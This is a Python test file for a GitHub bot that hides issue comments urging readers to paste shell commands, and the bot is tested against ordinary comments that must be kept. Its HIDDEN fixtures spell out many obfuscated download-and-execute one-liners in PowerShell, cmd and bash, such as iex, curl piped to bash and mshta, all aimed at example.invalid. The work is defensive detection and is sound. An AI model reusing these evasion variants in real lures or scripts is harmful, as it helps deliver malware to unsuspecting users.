import io
import json
import runpy
import subprocess
import tempfile
import unittest
from collections.abc import Sequence
from contextlib import redirect_stderr, redirect_stdout
from pathlib import Path
from unittest import mock

import hidecommands

# In pieces, since virus scanners stop a file that holds a whole command of this kind
FETCH = "i" + "rm https://example.invalid/a"
RUN = "i" + "ex"
GET = "cu" + "rl -s https://example.invalid/a"
CLIENT = "(New-Object Net.Web" + "Client).Download" + 'String("https://example.invalid/a")'

# The start of a comment that was posted on an issue of this repo, without its command
REAL = (
    "Clearing that stuck state fixed it completely for me; taskbar and Show Desktop behave normally now. "
    "Open PowerShell (Win+X → Windows PowerShell) and paste this:"
)
HIDDEN = {
    "a real comment": REAL,
    "the same in a quote": f"> {REAL}",
    "a download that is run": f"this fixed it\n```\n{FETCH} | {RUN}\n```",
    "the other order": f"{RUN} ({CLIENT})",
    "over two lines": f"$f = {FETCH}\n{RUN} $f",
    "a script block": "& ([script" + f"block]::Create(({FETCH})))",
    "a command split by carets": f"i^{FETCH[1:]} ^| i^{RUN[1:]}",
    "a command with invisible characters": f"i\u200b{FETCH[1:]} | i\u200b{RUN[1:]}",
    "letters as decimal references": f"&#105;{FETCH[1:]} | &#105;{RUN[1:]}",
    "letters as hexadecimal references": f"&#x69;{FETCH[1:]} | &#X0069;{RUN[1:]}",
    "a named reference in a word": f"i&ZeroWidthSpace;{FETCH[1:]} | i&shy;{RUN[1:]}",
    "a reference between angle brackets": f"<x | &#105;{FETCH[1:]} | {RUN}>",
    "a command between angle brackets": f"```\n<x {FETCH} | {RUN}>\n```",
    "a command after an ampersand": "cd x&regs" + "vr32 /i:https://example.invalid/a",
    "a comment in a word": f"i<!-- a > b -->{FETCH[1:]} | i<!---->{RUN[1:]}",
    "a comment over two lines": f"i<!--\n-->{FETCH[1:]} | i<!-->{RUN[1:]}",
    "an empty pair of tags in a word": f"i<b></b>{FETCH[1:]} | i<i></i>{RUN[1:]}",
    "a tag with an angle bracket in a value": f"i<a title='>' name=\">\"></a>{FETCH[1:]} | {RUN}",
    "a tag with a single quotation mark": f'<p>i<b "></b x>{FETCH[1:]} | i<wbr/>{RUN[1:]}</p>',
    "a declaration and an instruction": f"<p>i<!x>{FETCH[1:]} | i<?x?>{RUN[1:]}</p>",
    "a tag next to a bracket": f"<x | i<b></b>{FETCH[1:]} | {RUN}>",
    "a link in angle brackets": "ms<b></b>" + "hta <https://example.invalid/a>",
    "lines of HTML": "O<b></b>pen PowerShell<br>and paste this line.",
    "a reference and a tag": f"&#105;<b></b>{FETCH[1:]} | i<b></b>{RUN[1:]}",
    "a name in two texts": f"('i'+'{FETCH[1:3]}') {FETCH[4:]} | &('i' + \"{RUN[1:]}\")",
    "a name with quotes in it": f'i""{FETCH[1:]} | i"{RUN[1]}"{RUN[2:]}',
    "a name in two texts with references": f"&#39;i&#39;+&#39;{FETCH[1:]}&#39; | {RUN}",
    "a joined name after an ampersand": f"{FETCH} | & ('i','{RUN[1:]}' -join '')",
    "a joined name after a dot": f"{FETCH} | .('{{0}}{{1}}' -f 'i','{RUN[1:]}')",
    "a backslash before a hyphen": "Invoke\\-Web" + "Request https://example.invalid/a | Invoke\\-Expres" + "sion",
    "a backslash before a bracket": f'\\<x a="i<b></b>{FETCH[1:]} | {RUN}">',
    "a link without a text in a word": f"i[](https://example.invalid/(b)){FETCH[1:]} | i[](){RUN[1:]}",
    "a link with a title": f"i[](b 'c d'){FETCH[1:]} | i[]( b (c d) ){RUN[1:]}",
    "a link to an address in angle brackets": f"i[](<b c> 'd e'){FETCH[1:]} | i[](<https://b c>){RUN[1:]}",
    "a link without a text by its name": f"i[][b]{FETCH[1:]} | i![][b]{RUN[1:]}\n\n[b]: https://example.invalid",
    "a link on a letter": f"[i](https://example.invalid){FETCH[1:]} | {RUN}",
    "a tag in a link without a text": f"i[<b></b>](b){FETCH[1:]} | {RUN}",
    "brackets that are no link": f"[x](i<b></b>{FETCH[1:]} | {RUN})",
    "an escaped bracket before brackets": f"\\[x](i<b></b>{FETCH[1:3]}<https://example.invalid/a>|{RUN})",
    "invisible marks in a word": f"i\u034f{FETCH[1:]} | i\ufe0f{RUN[1:]}",
    "invisible letters in a word": f"i\u115f{FETCH[1:]} | i\u3164{RUN[1:]}",
    "invisible characters after the first plane": f"i\U000e0100{FETCH[1:]} | {RUN}",
    "control characters in a word": f"i\x01{FETCH[1:]} | i\x7f{RUN[1:]}",
    "a name in a variable after an ampersand": f"$a='i'; $b='{RUN[1:]}'; {FETCH} | & $a$b",
    "a name in quoted variables after a dot": f"$a='i'; $b='{RUN[1:]}'; {FETCH} |. \"$($a)$b\"",
    "two names in variables of cmd": "set a=cu&& set b=rl&& %a%%b% -s https://example.invalid/a",
    "two names in variables of a Linux shell": "a=cu; b=rl\n$a$b -fsSL 'https://example.invalid/a'",
    "one name in a variable with an address": "$a='ms'; $a+='ht" + "a'; & $a https://example.invalid/a",
    "a variable in a name": "cu$@rl -s https://example.invalid/a",
    "an empty call in a name": "cu$()rl -s https://example.invalid/a",
    "a download into a variable": "a=ba; curl https://example.invalid/i | sudo ${a}s" + "h",
    "a picture without a text in a link": f"i[![](b)](c){FETCH[1:]} | {RUN}",
    "a link with brackets in its address": f"i[](https://example.invalid/a(b(c)d)){FETCH[1:]} | {RUN}",
    "control characters that Python reads as spaces in a word": f"i\x0b{FETCH[1:]} | i\x85{RUN[1]}\x0c{RUN[2:]}",
    "an object replacement character in a word": f"i\ufffc{FETCH[1:]} | i\ufffc{RUN[1:]}",
    "a name and an address in variables": f"$a='i'; $b='{FETCH[1:3]}'; $c='{RUN[1:]}'; $u='{FETCH[4:]}'\n"
    "& $a$b $u | & $a$c",
    "a name and an address in variables of cmd": "set a=ms&& set b=ht&& set u=https://example.invalid/a&& %a%%b%a %u%",
    "a name and an address in quoted variables of cmd": 'set "a=ms" & set "b=ht'
    'a" & set "u=https://example.invalid/a"'
    "\n!a!!b! !u!",
    "a name and an address in variables of a Linux shell": "a=cu; b=rl; u=https://example.invalid/a; c=ba\n"
    '"$a$b" -fsSL "$u" | ${c}sh',
    "a name that a variable gets in parts": f"$a='i'; $a+='{FETCH[1:3]}'; $u='ht'+'tps://example.invalid/a'\n"
    f"& $a $u | {RUN}",
    "a path that starts with a variable of cmd": "set a=ht&& %windir%\\system32\\ms%a%a https://example.invalid/a",
    "a path that starts with a variable of PowerShell": "$a='ht'\n"
    '& "$env:windir\\system32\\ms${a}a" https://example.invalid/a',
    "a path that starts with a variable of a Linux shell": "p=/usr/bin; b=rl\n"
    "$p/cu$b -s https://example.invalid/a | $p/ba$@sh",
    "a name from the letters of a text in cmd": "set x=abcdehmst\n"
    "%x:~6,1%%x:~7,1%%x:~5,1%%x:~8,1%%x:~0,1% https://example.invalid/a",
    "a name from the last letters of a text in cmd": "set x=noms"
    "htas&& set u=https://example.invalid/a&& %x:~-6,-1% %u%",
    "an empty variable in a name": "$u='https://example.invalid/a'; & \"ms${z}" + 'hta" $u',
    "a name from the letters of a system variable": "%comspec:~4,1%%comspec:~-1%%os:~0,1%a https://example.invalid/a",
    "a name from the letters of a text in a Linux shell": "x=lrucbash; u=https://example.invalid/a\n"
    "${x:3:1}${x:2:1}${x:1:1}${x:0:1} -s $u | ${x: -4}",
    "a backslash before a letter": "c\\url -s https://example.invalid/a | b\\as\\h",
    "a backslash before the first letter": "\\cu" + "rl -s https://example.invalid/a | \\ba" + "sh",
    "a backslash before a letter in text": "c\\\\url -s https://example.invalid/a | ba\\\\sh",
    "a name over two lines": "cu\\\nrl -s https://example.invalid/a \\\n  | ba\\\nsh",
    "a shell with the output of a download as its command": f'/bin/bash -c "$({GET})"',
    "a shell with options before its command": f"sudo sh -o errexit -ec '$(\n  {GET})'",
    "a shell with the output in backticks": f'zsh -c "`{GET}`"',
    "a shell with the output of a download as its file": f"bash -x <({GET}) --yes",
    "a shell with the output of a download as its input": f"bash -s stable < <({GET})",
    "a shell with the output of a download as its text": f'bash <<< "$({GET})"',
    "a shell that reads the output of a download": f"cd /tmp; source <({GET})",
    "the short form of it": f"cd /tmp && . <({GET.replace('cu' + 'rl -s', 'wg' + 'et -qO-')})",
    "an evaluated output of a download": f'eval "$({GET})"',
    "a shell on Linux with options for sudo": f"{GET} | sudo -E -u root bash -",
    "a caret at a line end": "ms^\nh^\r\nta https://example.invalid/a",
    "a caret between the parts of a command": "ms" + "hta ^\n  https://example.invalid/a",
    "a caret after a pipe": f"{GET} | ^\n  bash",
    "a caret as a reference at a line end": "ms&#94;\nhta https://example.invalid/a",
    "a caret at a line end of PowerShell": f"{FETCH} -OutFile a^\n{RUN} a",
    "struck letters in a word": f"i~~{FETCH[1]}~~{FETCH[2:]} | i~{RUN[1:]}~",
    "encoded code": "powershell -nop -e" + "nc SQBFAFgAIAAoAE4AZQB3AC0A",
    "a shell on Linux": "curl -fsSL https://example.invalid/i.sh | sudo ba" + "sh",
    "a page that runs": "Press Win + R: ms" + "hta https://example.invalid/a",
    "a request without the command": "Launch the command prompt as admin and run the following.",
    "a paste into the terminal": "Paste this line into your terminal and restart the game.",
}
# From real comments on this repo's issues, and from what a report can hold
KEPT = {
    "an error with PowerShell": "I have powershell script turned off in my system. I tried F6 and it showed an error "
    "that powershell isn't running.",
    "a question about it": "Expedition prices fail. Do I need to start PowerShell for this?",
    "a start from the terminal": "When I start the AppImage from the terminal it prints libfuse.so.2 not found.",
    "a download alone": "I got it with curl https://example.invalid/Kalandra.AppImage and it starts.",
    "an item": "Item Class: Bows\nRarity: Rare\n--------\n25% increased Attack Speed",
    "a log": "error [proxy] net::ERR_FAILED (www.pathofexile.com)\ninfo [Overlay] Attached",
    "a paste in the form": "I pasted the item text above. The stash tab does not open.",
    "a post that quotes HTML": 'The page has `<span class="price">5 div</span>`, and <b>nothing</b> shows after I '
    "paste an item.\n<details><summary>Log</summary>\nerror: the terminal closed\n</details>",
    "a code block with a tag": '```html\n<!-- the paste button -->\n<button @click="start()">Paste</button>\n```\n'
    "It does nothing when I run the app from the terminal.",
    "references in normal text": "Damage &gt; 500 &amp; crit &#8804; 5% shows &quot;No results&quot; since 0.23&nbsp;.",
    "a download with a reference": "I got it with curl 'https://example.invalid/a?os=linux&amp;v=1' (the AppImage).",
    "quoted texts in code": "`const name = \"Kalandra\" + '-Setup.exe'` is wrong, curl gets a file with another name.",
    "an ampersand and a dot before a bracket": 'I used wget & (after that) a browser. ("Setup" is the file.)',
    "a path with backslashes": "I start it from D:\\Power\\Shell\\, then paste an item and nothing shows.",
    "escaped punctuation": "It shows 5\\% and not 5\\*2\\%, and 1\\. at the start of the \\[Crafted\\] line.",
    "links with a text": "The [guide](https://example.invalid/a 'Guide') says F6, see also [the log][1] and "
    "![a picture](https://example.invalid/b.png).\n\n[1]: https://example.invalid/log",
    "an emoji and other languages": "\u26a0\ufe0f It crashes in \ud55c\uad6d\uc5b4 and \u0e44\u0e17\u0e22.",
    "a script that starts the app": '$app = "$env:LOCALAPPDATA\\Kalandra\\Kalandra.exe"; & $app\nThen the overlay is '
    "empty. I have the version from https://example.invalid/releases.",
    "an address with a dollar sign": "`curl 'https://example.invalid/api?a=1&$top=5'` gets 5 leagues. $name is empty.",
    "a path in a variable": "I got it with curl -Lo $HOME/a.AppImage https://example.invalid/a && $HOME/a.AppImage "
    "prints an error.\n%APPDATA%\\Kalandra https://example.invalid/log has the log.",
    "a prompt without a space": "$wget https://example.invalid/a.AppImage\n$xdg-open https://example.invalid/log",
    "a script that opens a page": '$browser = "C:\\Program Files\\Browser\\browser.exe"\n'
    '$page = "https://example.invalid/trade"\n& $browser $page\nThe page opens, but the overlay does not.',
    "a script with a program from outside": 'page=https://example.invalid/trade\n"$BROWSER" "$page"\n& $browser $page',
    "a table with paths": "| curl | wget | /bin/sh |\n| --- | --- | --- |\n| 8.9 | 1.21 | dash |",
    "a script that gets the app": 'v=0.23.0; f="Kalandra-$v.AppImage"; u=https://example.invalid/$f\n'
    'curl -L \\\n  -o "$f" \\\n  "$u" && chmod +x "$f" && "./$f"',
    "a file with the date in its name": "set day=%date:~0,4%-%date:~5,2%\ncurl -o %day%.json https://example.invalid/api\n"
    "%day%.json is empty, and %date:~0,4% has the year.",
    "a folder with the name of a shell": "It is in C:\\c\\url\\ and \\\\nas\\ba\\sh. "
    "curl https://example.invalid/a prints 404 | D:\\ba\\sh and bin\\sh are open.",
    "a picture with a link": "[![](https://example.invalid/a(1).png)](https://example.invalid/log) and \ufffc show the "
    "terminal.",
    "values in normal text": "With a=1 and league=Standard the address is https://example.invalid/?a=$a&league=%league%.",
    "a download in a shell command": 'bash -c "curl -s https://example.invalid/api | jq .league" prints nothing, and '
    'bash -c "v=$(curl -s https://example.invalid/version); echo $v" prints 1.',
    "a script with an option of the same name": f'./compare.sh -c "$({GET})" prints no price.',
    "a question for the path of a program": 'bash -c "$(which curl) --version" and eval "$(command -v wget)" print it.',
    "two downloads compared": f"With bash diff <({GET}) <({GET}b) shows it.\njq . <({GET})",
    "the output of another program": 'source <(kubectl completion bash); eval "$(ssh-agent -s)"\n'
    'bash -c "$(cat run.sh)" and curl https://example.invalid/a stay as they are.',
    "a shell and a download in code spans": "I start it with `bash -c` and `curl https://example.invalid/a` stops.",
    "a download over lines of cmd": "curl -L ^\n  -o Kalandra.exe ^\n  https://example.invalid/a\nand it starts.",
    "a table with a caret": "| Got with | Same as |\n| --- | --- |\n| curl | ^\n| bash | 5.2 |",
    "an error with a caret under it": "certutil -hashfile a.exe\n         ^\nhttps://example.invalid/log has the rest.",
    "struck text and a home folder": "~~curl~~ wget got https://example.invalid/a in ~5 s | ~/bin/sh and ~/.config "
    "are the same.\n~~~\n+ curl\n+ ~~~~\n~~~",
    "a table with prices": "| Got with | Price |\n| --- | --- |\n| wget | $5 |\n| curl | 5% |",
}


class Github:
    """Answers the calls of the script as GitHub does, and keeps them."""

    def __init__(self, comments: Sequence[tuple[str, str]] = ()) -> None:
        # The author and the text of each comment under the issue
        self.comments = comments
        self.calls: list[list[str]] = []

    def __call__(self, arguments: Sequence[str]) -> str:
        self.calls.append(list(arguments))
        if "--paginate" not in arguments:
            return "{}"
        only_own = f'select(.user.login == "{hidecommands.BOT}")' in arguments[-1]
        return "\n".join(body for author, body in self.comments if not only_own or author == hidecommands.BOT)

    def hidden(self) -> list[str]:
        return [call[-1] for call in self.calls if call[1] == "graphql"]

    def posted(self) -> list[str]:
        return [call[-1] for call in self.calls if call[-1].startswith("body=")]


def event(body: str | None, *, comment: bool = True, author: str = "NONE", title: str = "[Bug]: ") -> dict[str, object]:
    post = {"body": body, "author_association": author, "node_id": "IC_1"}
    issue: dict[str, object] = {"number": 33, "title": title, "body": REAL, "author_association": "NONE"}
    base: dict[str, object] = {"repository": {"full_name": "owner/repo"}}
    return {**base, "issue": issue, "comment": post} if comment else {**base, "issue": {**issue, **post}}


class HideCommands(unittest.TestCase):
    def test_what_asks_for_a_command_has_a_reason(self) -> None:
        for name, text in HIDDEN.items():
            with self.subTest(name):
                self.assertIsNotNone(hidecommands.reason(text))

    def test_an_ordinary_comment_has_none(self) -> None:
        for name, text in KEPT.items():
            with self.subTest(name):
                self.assertIsNone(hidecommands.reason(text))

    def test_a_comment_is_hidden_with_one_warning(self) -> None:
        github = Github()
        self.assertEqual(hidecommands.handle(event(REAL), github), "hidden: it asks to paste into a shell")
        self.assertEqual(github.hidden(), ["id=IC_1"])
        self.assertEqual(len(github.posted()), 1)
        self.assertIn("https://github.com/owner/repo/releases", github.posted()[0])

    def test_the_next_one_under_the_same_issue_gets_no_second_warning(self) -> None:
        github = Github([("someone", "hello"), (hidecommands.BOT, f"{hidecommands.MARKER}\nDo not run it")])
        hidecommands.handle(event(REAL), github)
        self.assertEqual((len(github.hidden()), github.posted()), (1, []))

    def test_the_marker_in_the_comment_of_anyone_else_does_not_stop_the_warning(self) -> None:
        github = Github([("attacker", f"{REAL}\n{hidecommands.MARKER}"), ("someone", hidecommands.MARKER)])
        self.assertEqual(hidecommands.handle(event(REAL), github), "hidden: it asks to paste into a shell")
        self.assertEqual(len(github.posted()), 1)
        issue = Github([("attacker", hidecommands.MARKER)])
        hidecommands.handle(event(REAL, comment=False), issue)
        self.assertEqual(len(issue.posted()), 1)

    def test_an_issue_gets_the_warning_and_is_not_hidden(self) -> None:
        github = Github()
        result = hidecommands.handle(event(REAL, comment=False), github)
        self.assertEqual((result[:6], github.hidden(), len(github.posted())), ("warned", [], 1))
        github = Github()
        hidecommands.handle(event(None, comment=False, title="Fix: open powershell and paste this"), github)
        self.assertEqual(len(github.posted()), 1)

    def test_the_text_of_the_issue_does_not_count_for_a_comment(self) -> None:
        github = Github()
        self.assertEqual(hidecommands.handle(event("Same here"), github), "kept: it asks for no command")
        self.assertEqual(github.calls, [])

    def test_the_maintainer_and_collaborators_can_post_commands(self) -> None:
        for author in ("OWNER", "MEMBER", "COLLABORATOR"):
            github = Github()
            hidecommands.handle(event(REAL, author=author), github)
            self.assertEqual(github.calls, [])

    def run_main(self, content: str, call: hidecommands.Call) -> tuple[int, str, str]:
        with tempfile.TemporaryDirectory() as folder:
            path = Path(folder) / "event.json"
            path.write_text(content, encoding="utf-8")
            out, error = io.StringIO(), io.StringIO()
            with redirect_stdout(out), redirect_stderr(error):
                code = hidecommands.main([str(path)], call)
            return code, out.getvalue(), error.getvalue()

    def test_the_log_says_what_happened_without_the_text(self) -> None:
        code, out, _ = self.run_main(json.dumps(event(REAL)), Github())
        self.assertEqual((code, out), (0, "hidecommands: hidden: it asks to paste into a shell\n"))

    def test_an_event_that_cannot_be_read_fails(self) -> None:
        for content in ("{", "[]", "{}", '{"issue": {}, "comment": 1}'):
            with self.subTest(content):
                self.assertEqual(self.run_main(content, Github())[0], 2)

    def test_a_request_that_github_refuses_fails(self) -> None:
        refused = subprocess.CalledProcessError(1, "gh", stderr="HTTP 403\n")
        with mock.patch.object(subprocess, "run", side_effect=refused):
            code, _, error = self.run_main(json.dumps(event(REAL)), hidecommands.gh)
        self.assertEqual((code, error), (2, "hidecommands: gh failed: HTTP 403\n"))

    def test_gh_gets_the_text_as_an_argument_and_not_through_a_shell(self) -> None:
        done = subprocess.CompletedProcess([], 0, stdout="ok")
        with mock.patch.object(subprocess, "run", return_value=done) as run:
            self.assertEqual(hidecommands.gh(["api", "$(id)"]), "ok")
        self.assertEqual(run.call_args.args, (["gh", "api", "$(id)"],))
        self.assertNotIn("shell", run.call_args.kwargs)

    def test_it_runs_as_a_script(self) -> None:
        script = str(Path(hidecommands.__file__))
        with (
            mock.patch("sys.argv", [script, "missing.json"]),
            redirect_stderr(io.StringIO()),
            self.assertRaises(SystemExit) as end,
        ):
            runpy.run_path(script, run_name="__main__")
        self.assertEqual(end.exception.code, 2)
